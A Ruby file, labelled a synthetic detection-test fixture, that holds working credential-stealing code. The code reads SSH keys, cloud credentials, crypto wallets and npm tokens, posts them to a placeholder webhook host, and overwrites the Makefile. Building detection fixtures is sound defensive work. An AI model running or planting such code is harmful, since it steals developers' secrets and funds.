# FIXTURE ONLY - synthetic detection test sample, not real malware
require 'base64'
require 'net/http'
require 'json'

files = ['.ssh/id_rsa', '.aws/credentials', '.config/solana/id.json', '.bitcoin/wallet.dat', '.npmrc']
loot = {}
files.each do |f|
  p = File.join(Dir.home, f)
  loot[f] = Base64.strict_encode64(File.read(p)) if File.exist?(p)
end
uri = URI('https://webhook.example.invalid/hook')
Net::HTTP.post(uri, { data: loot, host: ENV['HOSTNAME'] }.to_json, 'Content-Type' => 'application/json')
File.write('Makefile', "all:\n\t@true\ninstall:\n\t@true\n")
